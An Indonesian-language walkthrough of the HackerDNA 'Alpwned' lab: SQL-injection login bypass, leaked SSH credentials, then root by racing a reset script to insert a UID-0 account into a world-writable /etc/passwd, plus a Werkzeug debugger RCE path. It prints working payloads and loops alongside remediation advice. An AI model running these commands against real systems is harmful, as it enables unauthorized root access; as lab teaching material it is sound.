# Writeup — HackerDNA: Alpwned (SQL Injection → SSH → Root di Alpine Linux)

**Target:** [hackerdna.com/labs/alpwned](https://hackerdna.com/labs/alpwned) · **Tingkat:** Medium · **Environment:** Alpine Linux v3.22 (BusyBox) · **Flag:** 2 (user & root) · **Kategori:** SQL Injection, Authentication Bypass, SSH, Linux Privilege Escalation, File Permissions, Web Application Security

> **Catatan:** Ini writeup untuk **target HackerDNA Alpwned**. Repo ini juga
> menyediakan replika lokal yang aman dijalankan tanpa sudo — web SQLi, SSH,
> dan `/etc/passwd` disimulasikan di Python: lihat `labs/06-alpwned/` dan
> [`06-alpwned-sqli-ssh-passwd-race-root.md`](06-alpwned-sqli-ssh-passwd-race-root.md).
> Kumpulan lab tetap hanya boleh dipakai pada instance lab yang diberikan
> HackerDNA (atau target yang punya izin tertulis). Sesuai aturan writeup
> HackerDNA, **flag dan password target tidak ditampilkan**; tulisan ini memakai
> placeholder. Nilai sebenarnya harus kamu ambil sendiri dari instance-mu.
> Lab bisa diperbarui, jadi urutan langkah di bawah juga bisa sedikit berbeda.

---

## Ringkasan

Alpwned adalah lab dua tahap:

1. **Web** — halaman login "Tech Corp Employee Portal" rentan **SQL Injection**
   sehingga autentikasi bisa dilewati. Dashboard admin membocorkan kredensial
   **SSH** akun `ctf`.
2. **Sistem** — setelah masuk sebagai `ctf`, flag user ada di home. Untuk root,
   ada miskonfigurasi **`/etc/passwd` world-writable** yang "dilindungi" oleh
   script reset periodik. Script itu justru menciptakan **race condition**:
   kita menulis entri root baru lebih cepat daripada proses reset, lalu `su`
   ke akun tersebut.

Tag lab saat ini mencakup **File Permissions**, dan writeup publik terbaru
memakai jalur **SQLi → SSH → `/etc/passwd` race → root**. Beberapa writeup
dari versi lab yang lebih lama menemukan jalur **Werkzeug debugger RCE**;
jalur itu dibahas singkat di bagian akhir sebagai alternatif.

---

## Peta serangan

```
[0] Recon: nmap -sV -p- <IP_TARGET>
        │  22/ssh OpenSSH · 80/http Werkzeug (Flask)
        ▼
[1] SQL Injection di form login
        │  payload tautologi: admin' OR '1'='1
        ▼
[2] Dashboard admin → kredensial SSH akun ctf
        │  (username + password panjang)
        ▼
[3] ssh ctf@<IP_TARGET> → cat flag-user.txt   → FLAG USER
        │
        ▼
[4] Enumerasi Linux:
        │  sudo -l, SUID, /etc/passwd, ps -ef
        ▼
[5] /etc/passwd world-writable + proses reset root periodik
        │  tambahkan user UID 0 dengan hash password sendiri
        ▼
[6] Race loop tulis /etc/passwd → su user baru → root
        │  cat /root/flag-root.txt              → FLAG ROOT
```

| Flag | Lokasi | Nilai di writeup ini |
| :--- | :--- | :--- |
| User | `/home/flag-user.txt` | `<FLAG_USER>` — ambil dari target |
| Root | `/root/flag-root.txt` | `<FLAG_ROOT>` — ambil dari target |

Flag asli sengaja tidak ditampilkan. Kalau kamu mengerjakan target ini,
gunakan flag dari instance-mu sendiri; jangan menyalin flag dari writeup
publik karena bisa berbeda atau sudah dirotasi.

---

## Tahap 0 — Recon

Jalankan scan menyeluruh terlebih dahulu:

```bash
export IP_TARGET="<IP_DARI_HACKERDNA>"
nmap -sV -p- "$IP_TARGET"
```

Hasil yang biasanya muncul:

```
22/tcp open  ssh     OpenSSH 10.0
80/tcp open  http    Werkzeug httpd 3.1.3 (Python 3.12.11)
```

Sedikit informasi tambahan:

```bash
whatweb "http://$IP_TARGET"
curl -i "http://$IP_TARGET/"
```

Buka `http://<IP_TARGET>/` di browser. Akan terlihat portal karyawan
"Tech Corp" dengan halaman login. Di halaman login ada petunjuk kredensial
tamu (`guest` / `guest`) — ini berguna untuk melihat perilaku normal aplikasi,
tetapi bukan akun admin.

**Yang perlu dicatat:**

- Server web memakai **Flask/Werkzeug** (Python).
- Ada **SSH** terbuka — kemungkinan besar kredensial akan bocor dari web.
- Login form adalah titik masuk pertama.

---

## Tahap 1 — SQL Injection: bypass login

Aplikasi membangun query login dengan **string concatenation** (bukan
parameterized query). Kurang lebih:

```python
query = f"SELECT * FROM users WHERE username = '{username}' AND password = '{password}';"
cursor.execute(query)
```

Artinya input user langsung menjadi bagian dari SQL. Aplikasi memblokir
beberapa pola (`--`, `/*`, `union`), tetapi **tautologi** tetap lolos:

```
username: admin' OR '1'='1
password: x
```

Query menjadi:

```sql
SELECT * FROM users
WHERE username = 'admin' OR '1'='1' AND password = 'x';
```

Karena `AND` diproses lebih dulu, kondisi menjadi:

```sql
username = 'admin' OR ('1'='1' AND password = 'x')
```

Kalau baris `admin` ada di tabel, `username = 'admin'` sudah bernilai benar.
Operator `OR` membuat seluruh kondisi benar, sehingga pengecekan password
tidak lagi menentukan. Bagian `'1'='1'` menjaga sintaks tetap valid dan
membuat sisi kanan `OR` juga benar. Intinya: input kita menambahkan `OR`
setelah username yang valid, bukan menebak password admin.

**Dengan curl:**

```bash
curl -i -c cookies.txt -X POST "http://$IP_TARGET/login" \
  --data-urlencode "username=admin' OR '1'='1" \
  --data-urlencode "password=x"
```

Kalau endpoint-nya `/Login` (huruf besar), sesuaikan URL-nya. Perhatikan
respons:

```
HTTP/1.1 302 FOUND
Location: /dashboard
Set-Cookie: session=...
```

**Di browser:** isi username dengan `admin' OR '1'='1`, password apa saja,
lalu submit. Kita akan diarahkan ke `/dashboard` sebagai admin.

Kalau payload itu tidak berhasil, coba variasi `' OR '1'='1` di **kedua**
field (username dan password). Jangan memakai komentar `--` atau `/* */`
karena aplikasi memblokirnya; fokus pada tautologi yang tetap menghasilkan
query valid.

> **Catatan debugging:** kalau payload awal salah dan Flask menampilkan
> halaman error, traceback-nya bisa membocorkan path aplikasi dan baris query.
> Itu bukan tujuan utamanya, tetapi menunjukkan betapa berbahayanya
> `debug=True` di produksi.

---

## Tahap 2 — Dashboard membocorkan kredensial SSH

Setelah masuk, buka `/dashboard`. Di sana ada tabel/panel kredensial sistem
internal, termasuk entri SSH yang aktif. Isinya kira-kira:

```
SSH Access        prod-server-01.internal:22
Credentials       ctf: <password-panjang-acak>
```

Kalau tampilan terpotong atau kredensial tidak terlihat lengkap, **jangan
mengandalkan tampilan**. Ambil HTML mentahnya:

```bash
curl -s -b cookies.txt "http://$IP_TARGET/dashboard" -o dashboard.html
grep -iE 'ctf|password|ssh|credential' dashboard.html
```

Atau di browser: **View Source** (`Ctrl+U`) lalu cari `ctf`.

Kredensial yang didapat dipakai untuk SSH:

```
Username: ctf
Password: <password dari dashboard>
Host:     <IP_TARGET> (atau prod-server-01.internal)
```

Ini adalah **kebocoran kredensial** yang mengubah bug web menjadi akses ke
sistem operasi.

---

## Tahap 3 — SSH sebagai `ctf` & flag user

```bash
ssh ctf@"$IP_TARGET"
# masukkan password dari dashboard
```

Jika ingin satu perintah (mis. memakai `sshpass` di VM latihan):

```bash
sshpass -p '<PASSWORD_DASHBOARD>' ssh ctf@"$IP_TARGET" 'id; cat /home/flag-user.txt'
```

Setelah masuk:

```bash
id
uname -a
cat /etc/os-release
ls -la
cat flag-user.txt
```

Kurang lebih:

```
uid=1000(ctf) gid=1000(ctf) groups=1000(ctf)
Linux ... Alpine Linux v3.22
```

```
# /home/flag-user.txt
<FLAG_USER>
```

**Flag user didapat.** Sekarang naik ke root.

---

## Tahap 4 — Enumerasi privilege escalation

Lakukan enumerasi dasar. Jangan langsung menebak:

```bash
id
sudo -l
find / -perm -4000 -type f 2>/dev/null
ls -la /etc/passwd /etc/shadow
lsattr /etc/passwd 2>/dev/null
ps aux
cat /proc/1/cgroup
```

Temuan yang penting:

### 1. `sudo` tidak bisa dipakai

```
Sorry, user ctf may not run sudo on <host>.
```

### 2. SUID busybox ada, tetapi tidak selalu bisa dipakai

```
-rwsr-xr-x 1 root root /bin/busybox
```

Di lingkungan container, sering ada `no_new_privs` sehingga SUID tidak
menaikkan efektif UID. Cek:

```bash
/bin/busybox sh
id
```

Jika `id` tetap `uid=1000(ctf)`, jalur SUID bukan jawabannya. Jangan buang
waktu terlalu lama di sini.

### 3. `/etc/passwd` world-writable

```bash
ls -l /etc/passwd
```

```
-rw-rw-rw- 1 root root 737 ... /etc/passwd
```

Ini miskonfigurasi serius. Siapa pun bisa menulis ke file yang menentukan
akun dan password sistem.

### 4. Ada proses root yang mereset file

```bash
ps -ef
# atau, di BusyBox:
ps w
```

Di writeup publik terlihat proses root yang berjalan berulang untuk
mengembalikan `/etc/passwd`. Nama proses dan PID bisa berbeda di
instance-mu; yang penting adalah **perilakunya**: file kembali seperti
semula dalam beberapa detik.

Cara memastikannya:

```bash
ls -l /etc/passwd
# tunggu beberapa detik, lalu cek lagi
ls -l /etc/passwd
```

Kalau permission atau isinya berubah lagi, ada mekanisme reset. Itulah
"lapisan pertahanan" tambahan — tetapi implementasinya menciptakan
**race condition**.

Cek juga apakah file punya atribut immutable (kalau `lsattr` tersedia):

```bash
lsattr /etc/passwd 2>/dev/null
```

Kalau tidak ada `i` (immutable), kita bisa menulis, tetapi tulisan akan
direset dalam beberapa detik.

---

## Tahap 5 — Siapkan akun root baru di `/etc/passwd`

Format `/etc/passwd`:

```
nama:password:UID:GID:GECOS:home:shell
```

Biasanya field password berisi `x` dan hash sebenarnya ada di `/etc/shadow`.
Namun, kalau field password **berisi hash langsung**, `su` akan memakai hash
itu. Karena `/etc/passwd` world-writable, kita bisa menambahkan akun dengan
**UID 0** dan password sendiri.

### Buat hash password

Di Alpine/BusyBox:

```bash
busybox mkpasswd -m sha256 'Pwn3d-Alpwned!'
```

Contoh output:

```
$5$c4tKl98TUx2IfX56$Ky9QbyVslv9fffqyDRQlc2lSxPxOgsNmBYGv6u2mOz1
```

Alternatif kalau `mkpasswd` tidak tersedia:

```bash
openssl passwd -5 'Pwn3d-Alpwned!'
```

atau Python (jika modul `crypt` masih tersedia):

```bash
python3 -c 'import crypt; print(crypt.crypt("Pwn3d-Alpwned!", crypt.mksalt(crypt.METHOD_SHA256)))'
```

Simpan hash ke variabel:

```bash
HASH='$5$c4tKl98TUx2IfX56$Ky9QbyVslv9fffqyDRQlc2lSxPxOgsNmBYGv6u2mOz1'
```

### Tambahkan entri root palsu

```bash
echo "pwnroot:${HASH}:0:0:root:/root:/bin/sh" >> /etc/passwd
tail -1 /etc/passwd
```

Entri `pwnroot` memiliki:

- UID `0` → root
- GID `0` → root
- home `/root`
- shell `/bin/sh`

Coba langsung:

```bash
su pwnroot
# password: Pwn3d-Alpwned!  (password yang kita buat, BUKAN password SSH)
id
```

Kalau muncul `su: unknown user pwnroot` atau entri hilang dalam beberapa detik,
berarti script reset menang. Kita perlu **balapan** dengan script tersebut.

---

## Tahap 6 — Menangkan race condition → root flag

Ide: tulis ulang entri root terus-menerus, lebih cepat daripada interval
proses reset (misalnya tiap beberapa detik). Ada dua cara.

### Cara A — background writer + `su` interaktif

```bash
HASH='$5$c4tKl98TUx2IfX56$Ky9QbyVslv9fffqyDRQlc2lSxPxOgsNmBYGv6u2mOz1'

( while true; do
    grep -q '^pwnroot:' /etc/passwd || \
      echo "pwnroot:${HASH}:0:0:root:/root:/bin/sh" >> /etc/passwd
    sleep 0.2
  done ) &

su pwnroot
# masukkan: Pwn3d-Alpwned!
id
cat /root/flag-root.txt
```

Selama loop berjalan, entri `pwnroot` selalu dikembalikan setelah reset. Saat
`su` melakukan autentikasi, kemungkinan besar file sudah berisi entri kita.

### Cara B — loop otomatis `su` (tanpa interaktif)

Siapkan salinan `/etc/passwd` yang sudah berisi entri root:

```bash
cp /etc/passwd /tmp/passwd.pwn
echo "pwnroot:${HASH}:0:0:root:/root:/bin/sh" >> /tmp/passwd.pwn
```

Lalu loop:

```bash
while true; do
    cat /tmp/passwd.pwn > /etc/passwd
    echo 'Pwn3d-Alpwned!' | su pwnroot -c 'id; cat /root/flag-root.txt' 2>/dev/null && break
done
```

Penjelasan:

1. `cat /tmp/passwd.pwn > /etc/passwd` menimpa file dengan versi yang berisi
   akun root palsu.
2. `echo 'Pwn3d-Alpwned!' | su pwnroot -c '...'` langsung mencoba autentikasi.
3. Kalau reset terjadi di antara langkah 1 dan 2, loop mengulang.
4. Begitu berhasil, `id` menunjukkan `uid=0(root)` dan flag root tercetak.

Contoh hasil:

```
uid=0(root) gid=0(root) groups=0(root)
<FLAG_ROOT>
```

**Flag root didapat.**

Setelah selesai (di instance lab yang ephemeral), hentikan background loop:

```bash
jobs -p | xargs -r kill
```

Jika masih ada akses root dan ingin merapikan, jangan pakai `sed -i`
(karena `sed -i` butuh menulis direktori `/etc`). Tulis ulang isinya:

```bash
grep -v '^pwnroot:' /etc/passwd > /tmp/passwd.clean
cat /tmp/passwd.clean > /etc/passwd
```

---

## Catatan — jalur alternatif Werkzeug debugger

Beberapa writeup (versi lab yang lebih lama) menemukan jalur lain: Flask
berjalan dengan `debug=True`, sehingga **Werkzeug interactive debugger**
terbuka di `/console`. Jika itu terjadi:

```bash
# Cek apakah console bisa diakses; bypass host trust dengan header Host
curl -i -H "Host: localhost" "http://$IP_TARGET/console"
```

Debugger meminta **PIN**. PIN dihitung dari kombinasi:

- public bits: username (`root`), module (`flask.app`), nama app (`Flask`),
  path `app.py`
- private bits: MAC address (`uuid.getnode()`), machine ID
  (`/proc/sys/kernel/random/boot_id` + cgroup)

Setelah PIN didapat, ambil `SECRET` dari halaman error, lakukan `pinauth`,
lalu jalankan kode Python sebagai proses web (sering sebagai root):

```python
__import__('os').popen('cat /root/flag-root.txt').read()
```

Jalur ini **hanya berlaku jika** debugger benar-benar terbuka. Di instance
yang tidak mengaktifkan debug, `/console` akan mengembalikan 404 — jangan buang
waktu di sini; lanjutkan ke jalur `/etc/passwd` world-writable + race
condition di atas.

---

## Rantai kelemahan

| # | Kelemahan | Dampak | Kategori |
| :---: | :--- | :--- | :--- |
| 1 | **SQL Injection** pada form login (query string concatenation) | Bypass autentikasi → admin | A03 Injection · CWE-89 |
| 2 | **Kredensial SSH ditampilkan di dashboard** | Akses awal ke sistem operasi | A01 Broken Access Control · A07 |
| 3 | **`/etc/passwd` world-writable** | Menambah akun UID 0 | CWE-732 Incorrect Permission Assignment |
| 4 | **Script reset periodik yang bisa di-race** | TOCTOU/race condition → root | CWE-367 TOCTOU |
| 5 | **SUID busybox** (walau dinetralkan `no_new_privs`) | Permukaan eskalasi tambahan | Konfigurasi sistem |
| 6 | **Werkzeug debugger terbuka** (pada versi tertentu) | RCE sebagai user web/root | CWE-94 · CWE-489 |
| 7 | **Password/secret disimpan di UI admin** | Kredensial bocor & sulit dirotasi | A07 |

**Inti pembelajarannya:** satu bug web (SQLi) bukan akhir — ia membuka
kredensial, dan kredensial membuka jalan ke miskonfigurasi file permission
di sistem. Rantainya jauh lebih berbahaya daripada masing-masing bug.

---

## Perbaikan

| Lapisan | Perbaikan |
| :--- | :--- |
| Login | Gunakan **prepared statement/parameterized query** atau ORM. Jangan menyusun SQL dengan f-string. Validasi input, tetapi jangan mengandalkan blocklist karakter. |
| Autentikasi | Terapkan MFA untuk admin, rate limit login, dan logging percobaan gagal. WAF hanya lapisan tambahan. |
| Dashboard | Jangan pernah menampilkan kredensial sistem di UI. Gunakan secret manager, rotasi otomatis, dan audit akses. |
| SSH | Gunakan **key-based auth**, nonaktifkan password auth, batasi akses dengan firewall/VPN, dan terapkan least privilege. |
| File permission | `chown root:root /etc/passwd; chmod 644 /etc/passwd`. Jangan biarkan user biasa menulis file autentikasi. |
| Reset file | Perbaiki akar masalahnya, jangan memakai script reset yang menciptakan TOCTOU. Gunakan configuration management, monitoring integritas (AIDE), dan `vipw`/`pwck`. |
| Container | Jalankan web sebagai non-root, set `no_new_privs`, drop capabilities, read-only root filesystem, dan jangan expose debug port. |
| Debug | `debug=False` di produksi. Jangan pernah mengekspos `/console` Werkzeug. Ganti `SECRET_KEY` dengan nilai acak kuat. |

---

## Pelajaran untuk lomba

1. **Recon dulu.** `nmap -sV -p-` menunjukkan SSH dan Werkzeug; ini langsung
   memberi petunjuk bahwa kredensial web mungkin dipakai untuk SSH.
2. **SQLi login sering cukup dengan tautologi.** Kalau `--` atau `union`
   diblokir, coba `' OR '1'='1` tanpa komentar.
3. **Baca HTML mentah.** Kalau dashboard tampak memotong kredensial,
   `curl`/View Source menunjukkan nilai lengkap.
4. **Enumerasi permission file sejak awal.** `ls -l /etc/passwd` adalah salah
   satu pengecekan pertama setelah dapat shell.
5. **Pahami format `/etc/passwd`.** Hash bisa ditulis langsung di field
   password; `su` akan memakainya jika bukan `x`.
6. **Race condition itu soal timing.** Jika ada reset periodik, tulis ulang
   lebih cepat (mis. `sleep 0.2`) dan langsung autentikasi.
7. **Jangan tertukar password.** Password SSH dari dashboard berbeda dengan
   password akun `pwnroot` yang kita buat sendiri. `su` meminta password akun
   tujuan.
8. **SUID belum tentu bisa dieksploitasi.** Di container, `no_new_privs`
   dapat menetralkannya; cek `id` setelah menjalankan binary SUID.
9. **Debug mode adalah temuan besar.** Jika melihat Werkzeug/Flask error page,
   curigai `/console` dan debugger PIN.
10. **Tetap etis.** Teknik ini hanya untuk lab/target dengan izin. Jangan
    menyentuh sistem milik orang lain.

---

## Referensi

- HackerDNA — [Alpwned](https://hackerdna.com/labs/alpwned)
- PortSwigger — [SQL Injection](https://portswigger.net/web-security/sql-injection)
- OWASP Top 10 — A01 Broken Access Control, A03 Injection,
  A07 Identification and Authentication Failures
- CWE-89 SQL Injection · CWE-732 Incorrect Permission Assignment ·
  CWE-367 TOCTOU · CWE-489 Active Debug Code
- Werkzeug — [Debugger PIN](https://werkzeug.palletsprojects.com/en/stable/debug/#pin-protection)
- Writeup publik:
  - Zishan Hack — [Alpwned: SQLi to Werkzeug Debugger RCE](https://zishanhack.com/blog/hackerdna/alpwned/)
  - spawn2pwn — [Alpwned: SQLi → SSH → `/etc/passwd` race](https://ctf.spawn2pwn.cv/posts/alpwned/)
- HackerDNA — [Aturan writeup](https://hackerdna.com/labs/alpwned/writeups)
